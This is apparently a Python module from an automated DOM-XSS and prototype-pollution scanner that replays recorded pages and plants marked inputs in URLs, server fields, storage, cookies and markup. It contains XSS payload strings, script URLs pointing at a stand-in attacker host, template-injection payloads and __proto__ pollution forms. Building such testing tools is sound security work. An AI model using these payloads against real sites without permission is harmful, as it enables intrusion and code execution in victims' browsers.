"""The hunt: learn what the page asks for, put marks there, see what comes out of the sinks."""
from __future__ import annotations

import hashlib
import html as htmllib
import json
import re
import sys
import time
from collections import Counter
from dataclasses import dataclass, field
from typing import Callable
from urllib.parse import parse_qsl, quote, urlencode, urlsplit, urlunsplit

from . import passive, private
from .capture import PUSHED, Recording
from .cards import CARDS
from .replay import ATTACKER, MARK, Plan, Replayer, Result, json_tags, leaves, poisoned, response_key

TRAPS_PER_RUN = 3000        # Chromium slows sharply above this many getters on one prototype
GUESSES_PER_RUN = 400
QUOTED = re.compile(r"""["'`]([A-Za-z_][\w.-]{1,39})["'`]""")
BEFORE_EQUALS = re.compile(r"""[\]?&"'`/^|(]([A-Za-z_][\w-]{1,39})=""")
WORD = re.compile(r"[.\[{,(]\s*[\"']?([A-Za-z_$][\w$-]{2,40})\b")
LITERAL = re.compile(r"\"([^\"\\\n]{1,60})\"|'([^'\\\n]{1,60})'|`([^`\\$\n]{1,60})`")
COOKIE_NAME = re.compile(r"cookies?\w{0,20}(?:\.(?:get|read|getItem|getJSON))?\(\s*[\"']([\w.-]{1,60})[\"']", re.I)
# Reading these through the prototype breaks the language itself (property descriptors, promises).
NEVER = {"get", "set", "value", "writable", "enumerable", "configurable", "then", "toJSON", "toString", "valueOf",
         "constructor", "prototype", "length", "hasOwnProperty", "isPrototypeOf", "propertyIsEnumerable",
         "toLocaleString", "next", "done", "return", "raw", "zqseed", "zqpolluted"}
DECIDES = re.compile(r"_*(type|typename|kind|event|action|op|cmd|command|method|topic|channel|state|status|mode|variant|role|locale|lang|t|e)", re.I)
TEXTY = re.compile(r"name|title|desc|bio|about|text|html|content|body|message|comment|label|caption|note|summary|tag|status|reason|headline|subject", re.I)
SINKY = re.compile(r"html|src|href|url|template|content|text|script|callback|title|body|icon|image|link|code|render|sanitiz", re.I)
STEP = {"runs": 0, "csp": 1, "raw": 2, "reaches": 3, "cleaned": 4, "crash": 4, "lead": 5, "saved": 6, "inside": 7, "encoded": 8, "escaped": 9}


@dataclass
class Source:
    """One place an attacker's text could enter, and how to put text there."""
    niche: str
    label: str
    put: Callable[[Plan, str, bool], None]
    mark: str = ""
    note: dict = field(default_factory=dict)


@dataclass
class Signal:
    niche: str
    title: str
    status: str
    where: str
    source: str = ""
    sink: str = ""
    evidence: dict = field(default_factory=dict)
    combines: list[str] = field(default_factory=list)
    poc: str | None = None

    @property
    def id(self) -> str:
        # Worked out from the cleaned text, so it is the same before and after the report is written.
        parts = urlsplit(private.link(self.where))
        path = re.sub(r"\d+", "N", parts.path + (parts.fragment.split("?")[0] if parts.fragment[:1] in ("/", "!") else ""))
        return hashlib.sha256(private.text(f"{self.niche}|{parts.hostname}{path}|{self.source}|{self.sink}").encode()).hexdigest()[:8]


@dataclass
class Hit:
    source: Source
    kind: str
    sink: str
    html: str
    event: dict


@dataclass
class Writer:
    """One way to set a name on Object.prototype, whatever door it comes through."""
    how: str
    put: Callable[[Plan, str, str], None]
    event: dict
    needs: str = "one-click"
    numeric: bool = False
    also: list[str] = field(default_factory=list)
    note: dict = field(default_factory=dict)


LIBRARY = re.compile(r"jquery|bootstrap|react|angular|vue|lodash|polyfill|vendor|moment|swiper|slick|gsap|core-js|webpack-runtime", re.I)
LISTY = {"map", "forEach", "filter", "reduce", "find", "some", "every", "slice", "join", "concat", "flatMap", "entries", "sort", "push"}
FORMS = ("__proto__[NAME]", "__proto__.NAME", "constructor[prototype][NAME]", "constructor.prototype.NAME")


# Characters a browser leaves alone in each part of an address, so the page sees what an attacker would type.
KEEP = {"query": "()*!,;:@/$'", "hash": "()*!,;:@/$'&=+?%{}[]|\\^~", "path": "()*!,;:@$'&=+~|"}
TLD = r"(?:com|net|org|io|co|app|dev|ai|cloud|tv|gg|me|xyz|shop|site|info|biz|edu|gov|example|test|co\.\w\w)"


def shape_of(message: str) -> str:
    """An error message without our marks or the names in quotes, so the same failure compares equal."""
    return re.sub(r"'[^']{0,60}'|\"[^\"]{0,60}\"|zq\w+(?:<zqi[^>]*>?|<z\w*)?", "*", message)


def payloads(kind: str, mark: str) -> list[str]:
    run = f"__nxexec('{mark}')"
    if kind == "html":
        return [f"{mark}<img src=x onerror={run}>", f"{mark}\"'></script></textarea></title></style><img src=x onerror={run}>",
                f"{mark}<b title=\"</textarea></title></style></xmp></noscript></iframe><img src=x onerror={run}>\">x</b>",
                f"{mark}<b title=\"https://{ATTACKER}/contenteditable/autofocus/onfocus={run}//\">x</b>"]
    if kind == "url":
        return [f"javascript:{run}//{mark}"]
    if kind == "script-url":
        return [f"https://{ATTACKER}/{mark}.js", f"//{ATTACKER}/{mark}.js", f".{ATTACKER}/{mark}.js", f"@{ATTACKER}/{mark}.js", f"data:text/javascript,{run}"]
    if kind == "js":
        # Addresses encode some quotes and not others, so say the same thing three ways.
        bare, tick = f"__nxexec(/{mark}/)", f"__nxexec(`{mark}`)"
        return [run, bare, tick, *(p for r in (bare, tick) for p in (f"'-{r}-'", f"\"-{r}-\"", f"';{r};//", f"\";{r};//", f");{r};//")), f"`-{bare}-`"]
    if kind == "template":
        return [f"{mark}{{{{constructor.constructor(\"{run}\")()}}}}", f"{mark}{{{{$on.constructor(\"{run}\")()}}}}"]
    return []


class Hunt:
    def __init__(self, rec: Recording, replayer: Replayer, *, say=lambda s: print(s, file=sys.stderr)):
        self.rec, self.rp, self.say = rec, replayer, say
        # "#/settings" is a view of its own. Every link we build stays on it, or we would be testing the home page.
        bare, _, self.fragment = rec.url.partition("#")
        self.routed = bool(re.match(r"[!/?]", self.fragment) or "=" in self.fragment)
        self.where = rec.url if self.fragment[:1] in ("/", "!") else bare
        self.host = urlsplit(rec.url).hostname or ""
        self.signals: dict[str, Signal] = {}
        self.sources: dict[str, Source] = {}
        self.hits: dict[tuple, Hit] = {}
        self.learned: dict[str, dict[str, dict]] = {}
        self.handlers: dict[int, dict] = {}
        self.writers: list[Writer] = []
        self.judged: set[tuple] = set()
        self.not_run: list[str] = []
        self.unstable: list[str] = []
        self.failed: Counter = Counter()
        self.unanswered: Counter = Counter()
        self.stats: dict = {}
        self.base = Result()
        self._n = Counter()

    # ------------------------------------------------------------------ plumbing
    def source(self, letter: str, niche: str, label: str, put, **note) -> Source:
        self._n[letter] += 1
        s = Source(niche, label, put, f"zq{letter}{self._n[letter]}x", note)
        self.sources[s.mark] = s
        return s

    @staticmethod
    def tag(s: Source, template: bool = False) -> str:
        return s.mark + ("{{191*7}}" if template else "") + f"<zqi id={s.mark}>"

    async def go(self, plan: Plan) -> Result:
        got = await self.rp.run(plan)
        if got.failed:
            self.failed[got.failed] += 1
        for e in got.of("learn"):
            self.learned.setdefault(e["what"], {}).setdefault(e["name"], e)
        for e in got.of("handler"):
            self.handlers.setdefault(e["index"], e)
        return got

    def fresh_errors(self, got: Result, control: Result | None = None) -> list[dict]:
        """Errors this run has that a run with nothing interesting planted does not."""
        known = {shape_of(e["message"]) for run in (self.base, control) if run for e in run.of("error")}
        return [e for e in got.of("error") if shape_of(e["message"]) not in known]

    def healthy(self, got: Result, control: Result | None = None) -> bool:
        if got.failed or not got.final:
            return False
        usual = (control if control and control.final else self.base).final["nodes"]
        return got.final["nodes"] >= 0.6 * min(usual, self.base.final["nodes"]) and not self.fresh_errors(got, control)

    def guilty(self, group: list[Source], got: Result, control: Result | None = None) -> list[Source]:
        """The sources new errors point at: named in the message, or read just before it was thrown."""
        fresh = self.fresh_errors(got, control)
        marks = {m for e in fresh for m in MARK.findall(e["message"])}
        read = {e.get("after") for e in fresh} - {None}
        return [s for s in group if s.mark in marks or (s.niche == "proto-gadget" and s.label in read)]

    def note(self, got: Result) -> None:
        """Turn what one replay saw into hits."""
        for e in got.of("sink"):
            s = self.sources.get(e["mark"])
            if s:
                kind = "template" if e.get("template") else e["kind"]
                key = (s.mark, kind, e["name"])
                old = self.hits.get(key)
                if old is None or STEP.get(e["html"], 4) < STEP.get(old.html, 4) or (e.get("edited") and not old.event.get("edited")):
                    self.hits[key] = Hit(s, kind, e["name"], e["html"], e)
        for m in got.final.get("math", []):
            if m in self.sources:
                self.hits.setdefault((m, "template", "page text"), Hit(self.sources[m], "template", "page text", "raw", {"near": "{{191*7}} came out as 1337", "stack": ""}))
        for r in got.requests:
            s = self.sources.get(r["mark"])
            if not s:
                continue
            if r["where"] == "path" and r["type"] in ("fetch", "xhr"):
                self.hits.setdefault((s.mark, "request", r["method"]), Hit(s, "request", r["method"], "reaches", {"near": r["url"], "stack": "", **r}))
            elif r["type"] == "script" and r["where"] in ("host", "path"):
                self.hits.setdefault((s.mark, "script-url", "script request"), Hit(s, "script-url", "script request", "reaches", {"near": r["url"], "stack": ""}))

    async def sweep(self, what: str, sources: list[Source], *, chunk: int, split: bool = True,
                    control: Callable[[Plan], None] | None = None, base: Callable[[], Plan] = lambda: Plan(click=True)) -> None:
        """Try many sources per replay, pressing everything. If that breaks the page, split until the culprit is alone.

        ``control`` plants something harmless the same way. Whatever that upsets is not any one source's fault.
        """
        if not sources:
            return
        import asyncio
        marks, queue, ran, began = {s.mark for s in sources}, [sources[i:i + chunk] for i in range(0, len(sources), chunk)], 0, time.time()

        async def one(group):
            nonlocal ran
            plan = base()
            for s in group:
                s.put(plan, self.tag(s, s.niche == "url-value"), False)
            got = await self.go(plan)
            ran += 1
            self.note(got)
            if self.healthy(got, usual):
                return
            named = self.guilty(group, got, usual)
            if len(group) == 1 or not split:
                self.unstable += [f"{what}: {s.label}" for s in group]
                return
            if named:
                # Errors name their cause. Blamed in two different groups means it breaks the page
                # wherever it is read; anything it reached before that has been noted already.
                for s in named:
                    if s.mark in blamed:
                        self.unstable.append(f"{what}: {s.label}")
                    else:
                        blamed.add(s.mark)
                        again.append(s)
                rest = [s for s in group if s not in named]
                if rest:
                    await one(rest)
                return
            await asyncio.gather(one(group[:len(group) // 2]), one(group[len(group) // 2:]))
        usual = None
        if control:
            harmless = base()
            control(harmless)
            usual = await self.go(harmless)
        blamed: set[str] = set()
        again: list[Source] = []
        await asyncio.gather(*(one(g) for g in queue))
        while again:
            batch, again[:] = list(again), []
            await asyncio.gather(*(one(batch[i:i + chunk]) for i in range(0, len(batch), chunk)))
        self.say(f"  {what:<34} {len(sources):>5} tried  {ran:>3} replays  {sum(k[0] in marks for k in self.hits):>3} reached a sink  {time.time() - began:4.0f}s")

    # ------------------------------------------------------------------ learning
    def words(self) -> list[str]:
        """Property names used anywhere in the page's code. Shortened names (1-2 letters) are skipped."""
        found = Counter()
        for body in [self.rec.document.text, *self.rec.scripts().values()]:
            found.update(WORD.findall(body))
        return [w for w, _ in found.most_common() if w not in NEVER and re.fullmatch(r"[A-Za-z_$][\w$]*", w)]

    async def learn(self) -> None:
        import asyncio
        self.base = await self.go(Plan(click=True))
        if self.base.failed or not self.base.final.get("nodes"):
            raise RuntimeError(f"the recording does not replay: {self.base.failed or 'the page came out empty'}")
        self.unanswered.update(set(self.base.unanswered))   # later runs miss requests we caused ourselves
        words = self.words()
        runs = [(seed, words[i:i + TRAPS_PER_RUN]) for i in range(0, len(words) or 1, TRAPS_PER_RUN) for seed in self.links_with({"zqseed": "zqseed"})]
        got = await asyncio.gather(*(self.go(Plan(url=seed, traps=t, click=True)) for seed, t in runs))
        got += await self.invent(runs)
        self.stats.update(words=len(words), trap_runs=len(runs), trap_failures=sum(bool(g.failed) for g in got),
                          clicks=self.base.final.get("clicks", {}))
        self.stats["learned"] = {k: len(v) for k, v in sorted(self.learned.items())}
        self.say(f"  learned what the page asks for    {', '.join(f'{v} {k}s' for k, v in self.stats['learned'].items()) or 'nothing'}")

    async def invent(self, runs: list[tuple[str, list[str]]]) -> list[Result]:
        """Work out what the calls nobody recorded should answer, from the fields the code asks for."""
        import asyncio
        all_runs: list[Result] = []
        known = -1
        while len(self.learned.get("answer", {})) > known and len(all_runs) < 5 * len(runs):
            known = len(self.learned.get("answer", {}))
            if not known:
                break
            self.rp.invented = self.answers(guess=True)
            all_runs += await asyncio.gather(*(self.go(Plan(url=seed, traps=t, click=True)) for seed, t in runs))
        self.rp.invented = self.answers(guess=False)
        if known > 0:
            self.base = await self.go(Plan(click=True))
            if self.base.of("error"):       # leaving a field out may be what breaks it; keep whichever answer upsets the page less
                plain, self.rp.invented = self.rp.invented, self.answers(guess=True)
                fuller = await self.go(Plan(click=True))
                if not fuller.failed and len(fuller.of("error")) < len(self.base.of("error")):
                    self.base = fuller
                else:
                    self.rp.invented = plain
            self.stats["invented_answers"] = {k: sorted(p for p in v if p) for k, v in self.fields_read().items()}
        return all_runs

    def fields_read(self) -> dict[str, set[str]]:
        """Endpoint -> paths the code read from our blank answers. Array methods mean the parent is a list."""
        out: dict[str, set[str]] = {}
        lists: dict[str, set[str]] = {}
        for full in self.learned.get("answer", {}):
            key, _, path = full.partition("|")
            parent, _, name = path.rpartition(".")
            if name in LISTY:
                lists.setdefault(key, set()).add(parent)
            else:
                out.setdefault(key, set()).add(path)
        for key, parents in lists.items():
            for p in sorted(parents - {""}, key=len):
                out[key] = {x for x in out.get(key, set()) if x != p} | {p + "[]"}
        return out

    def answers(self, *, guess: bool) -> dict[str, object]:
        """Blank answers in the shape seen so far. ``guess`` also tries every plain field as an object."""
        out = {}
        for key, paths in self.fields_read().items():
            def blank(at: str):
                value: dict = {"zqblank": f"{key}|{at}"}
                names = sorted({p[len(at):].split(".")[0] for p in paths if p.startswith(at) and p != at})
                for n in names:
                    inner = any(p.startswith(f"{at}{n}.") for p in paths)
                    if n.endswith("[]"):
                        value[n[:-2]] = [blank(f"{at}{n}.")]
                    elif inner and not any(x == n + "[]" for x in names):
                        value[n] = blank(f"{at}{n}.")
                    elif guess and n + "[]" not in names:
                        # Works as an object and in a counting loop, so either use shows itself.
                        value[n] = {"zqblank": f"{key}|{at}{n}.", "length": 1, "0": {"zqblank": f"{key}|{at}{n}[]."}}
                return value
            out[key] = blank("")
        return out

    def quoted_names(self) -> list[str]:
        """Every word the code has in quotes or in front of an equals sign inside a string or pattern."""
        known = {*self.learned.get("param", {}), *dict(parse_qsl(urlsplit(self.rec.url).query)), "zqseed", "zqpolluted", "zqcalm"}
        found = Counter()
        for body in [self.rec.document.text, *self.rec.scripts().values()]:
            found.update(QUOTED.findall(body))
            found.update(BEFORE_EQUALS.findall(body))
        return [n for n, _ in found.most_common() if n not in known and n not in NEVER]

    async def guess_names(self) -> None:
        """Try all those words as parameters. Offline that is free, and it finds the ones a hand-written parser reads."""
        import asyncio
        names, ran, began, before = self.quoted_names(), 0, time.time(), len(self.learned.get("param", {}))
        ways = len(self.links_with({}))
        calm = [await self.go(Plan(url=u, click=True)) for u in self.links_with({"zqcalm": "zqcalm"})]

        async def one(group: list[str], way: int):
            nonlocal ran
            usual = calm[way]
            marks = {f"zqu{i}x": n for i, n in enumerate(group)}
            pairs = {n: m for m, n in marks.items()}
            got = await self.go(Plan(url=self.links_with(pairs)[way], click=True))
            ran += 1
            for e in got.of("sink"):
                if e["mark"] in marks:
                    self.learned.setdefault("param", {}).setdefault(marks[e["mark"]], {"t": "learn", "what": "param", "name": marks[e["mark"]], "guessed": True})
            if self.healthy(got, usual):
                return
            if len(group) <= GUESSES_PER_RUN // 16:
                self.unstable.append(f"guessed parameter names: one of {', '.join(group[:6])} and {max(0, len(group) - 6)} more")
                return
            await asyncio.gather(one(group[:len(group) // 2], way), one(group[len(group) // 2:], way))
        await asyncio.gather(*(one(names[i:i + GUESSES_PER_RUN], way) for i in range(0, len(names), GUESSES_PER_RUN) for way in range(ways)))
        self.stats["guessed_names"] = len(names)
        self.say(f"  {'every word in the code, as a name':<34} {len(names):>5} tried  {ran:>3} replays  {len(self.learned.get('param', {})) - before:>3} are parameters  {time.time() - began:4.0f}s")

    # ------------------------------------------------------------------ places to put text
    def link(self, params: dict[str, str] | None = None, path: str | None = None) -> str:
        """This page's own address, on the same view, with some query parameters added."""
        p = urlsplit(self.rec.url)
        query = {**dict(parse_qsl(p.query, keep_blank_values=True)), **(params or {})}
        return urlunsplit((p.scheme, p.netloc, path if path is not None else p.path, urlencode(query, quote_via=quote), "")) + ("#" + self.fragment if self.fragment else "")

    def in_hash(self, url: str, pair: str) -> str:
        """``pair`` added to the hash, behind the view's own route when there is one."""
        bare, _, tail = url.partition("#")
        if tail == self.fragment and not self.routed:
            tail = ""       # a plain anchor names no view worth keeping
        return f"{bare}#{tail}{'' if not tail else '&' if '=' in tail or '?' in tail else '?'}{pair}"

    def links_with(self, pairs: dict[str, str]) -> list[str]:
        """Links that carry these pairs in the query and in the hash. On a view with a hash of its own that takes two,
        because a router that compares the whole hash won't open the view once something is added to it."""
        if not self.fragment:
            return [self.in_hash(self.link(pairs), urlencode(pairs))]
        return [self.link(pairs), self.in_hash(self.link(), urlencode(pairs))]

    def spelled(self, lead: str, text: str) -> str:
        """A link whose hash or query is exactly ``lead`` and ``text``, for parsers that take the whole thing apart."""
        bare, hash_, tail = self.link().partition("#")
        return f"{bare}{'&' if '?' in bare else '?'}{text}{hash_}{tail}" if lead == "?" else f"{bare}{lead}{text}"

    def url_sources(self) -> list[tuple[str, list[Source], int]]:
        names = [*self.learned.get("param", {}), *dict(parse_qsl(urlsplit(self.rec.url).query))]
        names = [n for n in dict.fromkeys(names) if n not in ("zqseed", "zqpolluted", "7331")]
        hidden = {n for n in names if n not in self.rec.url and not any(n + "=" in e.url for e in self.rec.entries)}

        def in_query(name):
            def put(plan, text, _replace):
                at = urlsplit(plan.url or self.link())
                q = {**dict(parse_qsl(at.query, keep_blank_values=True)), name: text}
                plan.url = urlunsplit((at.scheme, at.netloc, at.path, urlencode(q, quote_via=quote, safe=KEEP["query"]), at.fragment))
            return put

        def in_hash(name):
            def put(plan, text, _replace):
                plan.url = self.in_hash(plan.url or self.link(), f"{name}={quote(text, safe=KEEP['query'])}")
            return put

        def tail(lead):
            def put(plan, text, _replace):
                plan.url = urlunsplit((*urlsplit(self.link())[:3], "", "")) + lead + quote(text, safe=KEEP["hash"]) + ("#" + self.fragment if lead == "?" and self.fragment else "")
            return put

        def segment(i):
            def put(plan, text, _replace):
                parts = urlsplit(self.rec.url).path.split("/")
                parts[i] = quote(text, safe=KEEP["path"])
                plan.url = self.link(path="/".join(parts))
            return put

        def view(i):        # the same for "#/item/42"
            def put(plan, text, _replace):
                route, mark, rest = self.fragment.partition("?")
                parts = route.split("/")
                parts[i] = quote(text, safe=KEEP["path"])
                plan.url = f"{self.link().partition('#')[0]}#{'/'.join(parts)}{mark}{rest}"
            return put
        query = [self.source("q", "url-value", f"?{n}=", in_query(n), hidden=n in hidden) for n in names]
        in_tail = [self.source("h", "url-value", f"#{n}=", in_hash(n), hidden=n in hidden) for n in names]
        whole = [self.source("h", "url-value", label, tail(lead)) for label, lead in (("#...", "#"), ("#/...", "#/"), ("?...", "?"))]
        parts = urlsplit(self.rec.url).path.split("/")
        path = [self.source("p", "url-value", f"path segment {i} ({parts[i][:40]})", segment(i)) for i in range(1, len(parts)) if parts[i]]
        route = self.fragment.split("?")[0].split("/") if self.fragment[:1] in ("/", "!") else []
        path += [self.source("h", "url-value", f"#{'/'.join([*route[:i], 'VALUE', *route[i + 1:]])}", view(i)) for i in range(1, len(route)) if route[i]]
        return [("query parameters", query, 40), ("hash parameters", in_tail, 40), ("whole hash or query", whole, 1), ("path segments", path, 1)]

    def field_sources(self) -> tuple[list[Source], list[Source], list[Source]]:
        """Every string the server sent: free text, then ids and enums, then the ones that pick a branch.

        Changing ``type`` sends the page down another path without any error, so it is never
        changed together with the fields that path would have drawn.
        """
        first, rest, picks, seen = [], [], [], set()
        bodies = [(response_key(e), e.json()) for e in self.rec.entries if e.body and "javascript" not in e.mime]
        for key, data in [*bodies, *json_tags(self.rec.document.text)]:
            if data is None:
                continue
            for path, value in leaves(data):
                push = key.split(" ")[0] in PUSHED
                if (key, path) in seen or not path or push and not path.startswith("[].data"):
                    continue
                seen.add((key, path))

                def put(plan, text, replace, at=(key, path)):
                    plan.fields[at] = text
                    plan.replace = plan.replace or replace
                name = path.rsplit(".", 1)[-1]
                shown = path.removeprefix("[].data").removeprefix(".") or "the whole message" if push else path
                s = self.source("a", "pushed" if push else "api-field", f"{key} -> {shown}", put, endpoint=key, field=path)
                (first if " " in value.strip() else picks if DECIDES.fullmatch(name) or path.endswith("[]") else first if TEXTY.search(name) else rest).append(s)
        for key, paths in self.fields_read().items():     # answers we never saw: every field is a guess
            for path in sorted(paths):
                if any(p.startswith((path + ".", path + "[]")) for p in paths):
                    continue

                def put(plan, text, replace, at=(key, path)):
                    plan.fields[at] = text
                first.append(self.source("a", "api-field", f"{key} -> {path}", put, endpoint=key, field=path, invented=key))
        return first, rest, picks

    def option_sources(self) -> list[Source]:
        out = []
        for name, e in self.learned.get("option", {}).items():
            def put(plan, text, _replace, name=name):
                plan.pollute.append((name, text))
            out.append(self.source("o", "proto-gadget", name, put, read_at=e.get("stack", ""), beside=e.get("own", []), invented=e.get("invented", "")))
        # Names read by one file break together, so keep them together, the site's own code first.
        def order(s):
            at = re.search(r"https?://([^/\s:]+)[^\s?#]*", s.note["read_at"].split("\n")[0])
            where = at.group(0) if at else ""
            library = bool(at) and (not at.group(1).endswith(self.rp.site) or bool(LIBRARY.search(where)))
            return library, re.sub(r"[:\d]+\)?$", "", where), not SINKY.search(s.label)
        return sorted(out, key=order)

    def clobber_sources(self, names: list[str], *, document: bool = False) -> list[Source]:
        out = []
        for full in names:
            name, _, prop = full.partition(".")

            def put(plan, text, _replace, name=name, prop=prop):
                value = htmllib.escape(text if re.match(r"(?:[a-z]+:|//)", text) else "cid:" + text, quote=True)
                if document:
                    plan.markup += f'<img class=zqplant0 name="{name}" src="{value}">'
                elif prop:
                    plan.markup += f'<a class=zqplant0 id="{name}"></a><a class=zqplant0 id="{name}" name="{prop}" href="{value}"></a>'
                else:
                    plan.markup += f'<a class=zqplant0 id="{name}" href="{value}"></a>'
            out.append(self.source("c", "clobber", ("document." if document else "window.") + full, put))
        return out

    def shapes(self) -> dict[str, tuple[str, dict]]:
        """The simplest element that matches each selector the page's code uses."""
        shapes: dict[str, tuple[str, dict]] = {}
        for sel in self.learned.get("selector", {}):
            for part in sel.split(","):
                last = re.split(r"[\s>+~]+", re.sub(r":(?:not|is|where|has)\([^)]*\)|::?[\w-]+", "", part).strip())[-1]
                m = re.fullmatch(r"([a-z][\w-]*)?((?:#[\w-]+|\.[\w-]+|\[[^\]]+\])*)", last, re.I)
                if not m or not m.group(2) or (m.group(1) or "").lower() in ("html", "body", "head", "script", "style", "link", "meta", "iframe"):
                    continue
                fixed: dict[str, str] = {}
                for bit in re.findall(r"#[\w-]+|\.[\w-]+|\[[^\]]+\]", m.group(2)):
                    if bit[0] == "#":
                        fixed["id"] = bit[1:]
                    elif bit[0] == ".":
                        fixed["class"] = (fixed.get("class", "") + " " + bit[1:]).strip()
                    else:
                        a = re.match(r"\[\s*([\w:.-]+)\s*(?:[~|^$*]?=\s*[\"']?([^\"'\]]*))?", bit)
                        if a:
                            fixed[a.group(1).lower()] = a.group(2) if a.group(2) is not None else ""
                shapes[last] = (m.group(1) or "div", fixed)
        return shapes

    async def markup(self) -> None:
        """Plant bare elements to learn which attributes their code reads, then fill those in."""
        shapes = self.shapes()
        bare = [f"<{tag}" + "".join(f' {k}="{htmllib.escape(v, quote=True)}"' for k, v in fixed.items()) + ">zq</" + tag + ">" for tag, fixed in shapes.values()]
        if bare:
            await self.go(Plan(markup="".join(bare), click=True))
        # Some elements upset the page just by being there. Find those first, on their own.
        plain = {sel: Source("markup-gadget", sel, lambda plan, _t, _r, html=html: setattr(plan, "markup", plan.markup + html), f"zqb{i}x")
                 for i, (sel, html) in enumerate(zip(shapes, bare))}
        before = len(self.unstable)
        await self.sweep("elements the page looks for", list(plain.values()), chunk=len(plain) or 1)
        upset = {u.partition(": ")[2] for u in self.unstable[before:]}
        everything = self.markup_sources(shapes)
        await self.sweep("  what their attributes feed", [s for s in everything if s.note["selector"] not in upset], chunk=1500)
        for sel in sorted(upset):
            await self.sweep(f"  {sel[:28]} (upsets the page)", [s for s in everything if s.note["selector"] == sel], chunk=1500, split=False)

    def markup_sources(self, shapes: dict[str, tuple[str, dict]]) -> list[Source]:
        attrs = [a for a in self.learned.get("attr", {}) if re.fullmatch(r"[\w:.-]+", a)]
        out = []
        for sel, (tag, fixed) in shapes.items():
            for attr in [*attrs, *(a for a, v in fixed.items() if not v and a.startswith("data-") and a not in attrs), "(text)"]:
                if fixed.get(attr):
                    continue

                def put(plan, text, _replace, sel=sel, tag=tag, fixed=fixed, attr=attr):
                    esc = lambda v: htmllib.escape(v, quote=True)  # noqa: E731
                    kept = "".join(f' {k}="{esc(v)}"' for k, v in fixed.items() if k != attr)
                    own = "" if attr == "(text)" else f' {attr}="{esc(text)}"'
                    plan.markup += f"<{tag}{kept}{own}>{esc(text) if attr == '(text)' else ''}</{tag}>"
                out.append(self.source("d", "markup-gadget", f"{sel} {attr}", put, selector=sel, attribute=attr))
        return out

    def storage_sources(self) -> list[Source]:
        out = []
        for area in ("local", "session"):
            for key in self.learned.get(area, {}):
                now = self.rec.storage[area].get(key)
                try:
                    data = json.loads(now) if now else None
                except ValueError:
                    data = None
                paths = [p for p, _ in leaves(data)] if isinstance(data, (dict, list)) else [""]
                for path in dict.fromkeys(paths):
                    def put(plan, text, _replace, area=area, key=key, path=path, data=data):
                        from .replay import marked
                        store = getattr(plan, area)
                        so_far = json.loads(store[key]) if path and key in store else data
                        store[key] = json.dumps(marked(so_far, {path: text}, True)) if path else text
                    out.append(self.source("s", "storage", f"{area}Storage[{key!r}]" + (f".{path}" if path else ""), put))
        if self.learned.get("cookie"):
            names = {n for body in [self.rec.document.text, *self.rec.scripts().values()] for n in COOKIE_NAME.findall(body)}
            for name in sorted(names | set(self.learned.get("cookie-name", {}))):
                def put(plan, text, _replace, name=name):     # only ; ends a cookie, everything else is kept as is
                    plan.cookies.append(f"{name}={text.replace(';', '%3B')}")
                out.append(self.source("s", "storage", f"cookie {name}", put))
        return out

    # ------------------------------------------------------------------ the stages
    async def run(self, saved: Callable[[], None] = lambda: None) -> list[Signal]:
        """Every stage proves its own hits, then ``saved`` is called, so a run cut short keeps what it found."""
        self.say(f"[*] replaying {self.where} (offline, {len(self.rec.entries)} recorded responses)")
        await self.learn()
        first, rest, picks = self.field_sources()
        stages: list[tuple[str, Callable]] = [("link values", self.links), ("pollution", self.pollution_writers),
            ("server fields", lambda: self.sweep("server fields (free text)", first, chunk=60)),
            ("messages", self.messages), ("ambient", self.ambient), ("storage", lambda: self.sweep("browser storage", self.storage_sources(), chunk=30)),
            ("clobbering", self.clobber), ("markup", self.markup),
            ("server ids and urls", lambda: self.sweep("server fields (ids, urls)", rest, chunk=40)),
            ("server fields that pick a branch", lambda: self.sweep("server fields (types, states)", picks, chunk=8)),
            ("unset options", self.options), ("chains", self.chains)]
        self.not_run = [name for name, _ in stages]
        for card, seen, where, evidence in passive.check(self.rec):
            self.add(Signal(card, seen, "lead", where, evidence=evidence))
        self.page_facts()
        saved()
        for name, stage in stages:
            await stage()
            self.add_writers()
            await self.prove()
            self.not_run.remove(name)
            self.combine()
            saved()
        return self.ranked()

    async def options(self) -> None:
        def calm(plan):
            plan.pollute.extend([("zqcalm1", "zqcalm<zqi>"), ("zqcalm2", "zqcalm<zqi>")])
        sources = self.option_sources()
        await self.sweep("unset options", sources, chunk=25, control=calm)
        # A polluted name shows up in every for...in loop, and some loops crash on it before the
        # option is used. That hides a good sink, so look again with names those loops can't see.
        reached, broken = {k[0] for k in self.hits}, {u.partition(": ")[2] for u in self.unstable}
        alone = await self.go(Plan(click=True, pollute=[("zqcalm1", "zqcalm<zqi>")]))
        always = self.fresh_errors(alone)
        hidden = [s for s in sources if s.mark not in reached and (always or s.label in broken)]
        if not hidden:
            return
        again = []
        for s in hidden:
            def put(plan, text, replace, s=s):
                s.put(plan, text, replace)
                plan.unseen = True
            again.append(self.source("o", "proto-gadget", s.label, put, **s.note, crash=True))
        await self.sweep("  the same, if loops didn't see them", again, chunk=25, control=calm, base=lambda: Plan(click=True, unseen=True))
        for s in again:
            if any(k[0] == s.mark for k in self.hits):      # what stops it when it's planted the way a link would
                plan = Plan(click=True)
                next(x for x in hidden if x.label == s.label).put(plan, self.tag(s), False)
                stop = next(iter(self.fresh_errors(await self.go(plan))), None)
                s.note["crash"] = f"{stop['message']}, at {(stop.get('stack') or 'an unknown line').splitlines()[0]}" if stop else "no error was seen, so compare the two runs by hand"

    async def links(self) -> None:
        await self.guess_names()
        import asyncio
        await asyncio.gather(*(self.sweep(what, group, chunk=chunk) for what, group, chunk in self.url_sources()))

    async def pollution_writers(self) -> None:
        """Every known way to spell a prototype key, all in one link per position in the address."""
        import asyncio
        shapes = [shape.replace("NAME", name) for name in ("zqpolluted", "7331") for shape in FORMS]
        leads = ["#", "#?", "#!?", "#/?", "?"]
        if self.routed:
            leads.append(f"#{self.fragment}{'&' if '=' in self.fragment or '?' in self.fragment else '?'}")
        both = "&".join(f"{shape}=zqform{i}" for i, shape in enumerate(shapes))
        got = await asyncio.gather(*(self.go(Plan(url=self.spelled(lead, both), click=True)) for lead in leads))
        found: dict[str, list[tuple[str, str, dict]]] = {}
        for lead, g in zip(leads, got):
            for e in g.of("polluted"):
                form = re.search(r"zqform(\d)", e["value"])
                shape = shapes[int(form.group(1))] if form else e["name"]
                found.setdefault(e["stack"].split("\n")[0], []).append((lead, shape.replace(e["name"], "NAME"), e))
        for forms in found.values():            # one parser is one signal, however many spellings it takes
            named = [f for f in forms if f[2]["name"] == "zqpolluted"]
            lead, shape, e = (named or forms)[0]

            def put(plan, name, text, lead=lead, shape=shape):
                plan.url = self.spelled(lead, f"{shape.replace('NAME', name)}={quote(text, safe='')}")
